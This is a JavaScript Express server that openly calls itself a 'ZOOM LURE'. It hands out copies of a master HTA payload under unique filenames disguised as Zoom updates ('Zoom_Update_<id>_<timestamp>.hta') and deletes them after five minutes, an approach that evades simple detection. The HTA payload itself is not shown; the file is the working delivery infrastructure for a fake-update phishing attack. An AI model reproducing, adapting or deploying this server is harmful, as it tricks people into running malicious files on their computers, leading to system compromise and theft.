const express = require('express');
const path = require('path');
const fs = require('fs');
const { v4: uuidv4 } = require('uuid');

const app = express();
const PORT = process.env.PORT || 3000;

// Dynamic paths - works on ANY server environment
const PAYLOAD_DIR = path.join(__dirname, 'payload');
const MASTER_FILE = path.join(PAYLOAD_DIR, 'master.hta');

// Serve static HTML files from root
app.use(express.static(path.join(__dirname)));

// Generate unique payload endpoint (replaces post.php)
app.get('/post.php', (req, res) => {
    if (req.query.route !== 'get-unique-payload') {
        return res.status(404).json({ error: 'Invalid route' });
    }

    // Verify master file exists
    if (!fs.existsSync(MASTER_FILE)) {
        console.error(`[ERROR] Master payload missing at: ${MASTER_FILE}`);
        return res.status(500).json({ 
            error: 'Master payload not found',
            debug_path: MASTER_FILE,
            cwd: __dirname 
        });
    }

    // Generate UNIQUE filename using UUID + timestamp
    const uniqueId = uuidv4().split('-')[0];
    const timestamp = Date.now().toString(36);
    const uniqueFilename = `Zoom_Update_${uniqueId}_${timestamp}.hta`;
    
    // Copy master to unique file
    const uniquePath = path.join(PAYLOAD_DIR, uniqueFilename);
    try {
        fs.copyFileSync(MASTER_FILE, uniquePath);
        
        // Auto-delete after 5 minutes to prevent disk fill
        setTimeout(() => {
            try { fs.unlinkSync(uniquePath); } catch(e) {}
        }, 300000);
        
        return res.json({
            filename: uniqueFilename,
            url: `/payload/${uniqueFilename}`
        });
    } catch (err) {
        console.error('[ERROR] Failed to copy payload:', err);
        return res.status(500).json({ error: 'Payload generation failed' });
    }
});

// Serve payload files directly
app.use('/payload', express.static(PAYLOAD_DIR));

app.listen(PORT, () => {
    console.log(`[ZOOM LURE] Server running on port ${PORT}`);
    console.log(`[DEBUG] Payload dir: ${PAYLOAD_DIR}`);
    console.log(`[DEBUG] Master file exists: ${fs.existsSync(MASTER_FILE)}`);
});